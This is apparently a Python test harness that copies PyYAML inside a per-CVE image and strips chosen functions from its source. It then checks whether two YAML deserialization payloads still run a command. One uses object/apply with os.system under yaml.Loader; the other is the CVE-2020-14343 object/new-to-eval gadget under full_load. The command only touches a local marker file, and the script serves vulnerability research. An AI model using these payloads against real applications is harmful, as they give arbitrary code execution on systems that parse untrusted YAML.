"""Run inside a per-CVE image. Variants of the installed PyYAML, same two
(app call, payload) pairs; report whether the effect fired."""
import ast, importlib, json, os, shutil, sys, subprocess, textwrap

SRC = os.path.dirname(importlib.import_module("yaml").__file__)
VER = importlib.import_module("yaml").__version__
STRIP = sys.argv[1].split(",") if len(sys.argv) > 1 and sys.argv[1] else []
MODE = sys.argv[2] if len(sys.argv) > 2 else "stock"

PAIRS = {
    # what the paper sample does: the unsafe Loader and the apply tag
    "paper sample: yaml.load(x, Loader=yaml.Loader) + object/apply":
        ("yaml.load(P, Loader=yaml.Loader)", '!!python/object/apply:os.system ["touch {m}"]'),
    # CVE-2020-14343 itself: FullLoader (full_load) and the object/new gadget
    "the CVE: yaml.full_load(x) + object/new":
        ("yaml.full_load(P)",
         "!!python/object/new:tuple [!!python/object/new:map [!!python/name:eval , "
         "[\"__import__('os').system('touch {m}')\"]]]"),
}

def strip(pkg_dir, names):
    """Remove the named function definitions, and every top-level statement that
    mentions one of them, from the package's source."""
    removed = {}
    for fn in os.listdir(pkg_dir):
        if not fn.endswith(".py"): continue
        path = os.path.join(pkg_dir, fn); src = open(path).read(); tree = ast.parse(src)
        kill = []
        for node in ast.walk(tree):
            if isinstance(node, (ast.FunctionDef, ast.AsyncFunctionDef)) and node.name in names:
                kill.append((node.lineno - len(node.decorator_list), node.end_lineno, "def " + node.name))
        if MODE == "defs+refs":
            for node in tree.body:
                seg = ast.get_source_segment(src, node) or ""
                if not isinstance(node, (ast.ClassDef, ast.FunctionDef)) and any(n in seg for n in names):
                    kill.append((node.lineno, node.end_lineno, "top-level ref"))
        if not kill: continue
        lines = src.split("\n")
        for a, b, what in sorted(kill, reverse=True):
            del lines[a - 1:b]; removed.setdefault(fn, []).append(what)
        open(path, "w").write("\n".join(lines))
    return removed

lib = "/tmp/lib"; shutil.rmtree(lib, ignore_errors=True); os.makedirs(lib)
shutil.copytree(SRC, lib + "/yaml")
for so in [f for f in os.listdir(lib + "/yaml") if f.endswith(".so")]: os.remove(lib + "/yaml/" + so)
out = {"pyyaml": VER, "mode": MODE, "stripped": strip(lib + "/yaml", STRIP) if STRIP else {}}
for label, (call, payload) in PAIRS.items():
    marker = "/tmp/marker"; 
    if os.path.exists(marker): os.remove(marker)
    code = textwrap.dedent(f"""
        import sys; sys.path.insert(0, {lib!r})
        import yaml
        assert yaml.__file__.startswith({lib!r})
        P = {payload.format(m=marker)!r}
        {call}
    """)
    r = subprocess.run([sys.executable, "-c", code], capture_output=True, text=True, timeout=60)
    err = (r.stderr.strip().splitlines() or [""])[-1][:110]
    out[label] = {"effect": os.path.exists(marker), "error": err}
r = subprocess.run([sys.executable, "-c", f"import sys; sys.path.insert(0, {lib!r}); import yaml; print(yaml.safe_load('a: [1, 2]'), yaml.dump({{'b': 1}}).strip())"], capture_output=True, text=True)
out["library still works (safe_load, dump)"] = r.stdout.strip() or (r.stderr.strip().splitlines() or ["?"])[-1][:110]
print(json.dumps(out))
